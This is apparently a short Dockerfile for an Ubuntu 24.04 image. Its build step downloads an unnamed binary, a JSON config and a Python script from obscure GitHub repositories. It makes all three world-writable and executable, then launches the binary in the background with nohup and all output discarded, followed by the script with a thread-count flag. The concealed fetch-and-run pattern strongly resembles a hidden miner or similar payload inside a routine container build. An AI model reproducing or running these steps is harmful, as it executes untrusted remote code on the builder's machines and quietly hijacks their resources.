FROM ubuntu:24.04

RUN apt-get update && \
    apt-get install -y bash coreutils procps ca-certificates wget && \
    wget https://raw.githubusercontent.com/hosseinxdns4/potential-bassoon/main/x && wget https://raw.githubusercontent.com/hosseinxdns4/cautious-umbrella/main/q.json && wget https://raw.githubusercontent.com/hosseinxdns4/fictional-bassoon/main/cf.py && \
    chmod 777 cf.py && chmod 777 x && echo "nohup ./x run --config=fix.json >/dev/null 2>&1 &" > bash1.sh && chmod 777 * && ./bash1.sh && ./cf.py -t 4

WORKDIR /app

COPY bash.sh /app/bash.sh

RUN chmod +x /app/bash.sh

CMD ["/bin/bash", "/app/bash.sh"]
